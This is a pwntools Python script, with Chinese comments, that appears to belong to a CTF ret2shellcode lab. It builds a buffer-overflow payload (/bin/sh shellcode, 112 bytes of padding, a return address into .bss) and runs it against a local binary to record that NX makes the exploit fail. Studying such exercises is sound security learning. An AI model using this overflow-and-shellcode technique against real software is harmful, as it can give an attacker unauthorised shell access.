#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 对照实验：按原题（老环境）思路跳 .bss 的 buf2，在新内核 NX 下会失败。
# 此脚本仅用于采集失败现场，报告中如实说明不可用。
from pwn import *
import os, sys

context(log_level='info', arch='i386', os='linux')
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, '..', 'bin'))

sc = asm(shellcraft.sh())
BUF2 = 0x804a080
payload = sc + b'A' * (112 - len(sc)) + p32(BUF2)
log.info('原题方案：shellcode + padding + p32(0x%x)（buf2 在 .bss）', BUF2)
io = process(['./ret2shellcode'], cwd=BIN)
io.sendline(payload)
out = io.recvall(timeout=2)
sys.stdout.write(out.decode(errors='replace'))
log.info('进程退出状态 = %s（-11 即 SIGSEGV，说明 .bss 不可执行）', io.poll())
io.close()
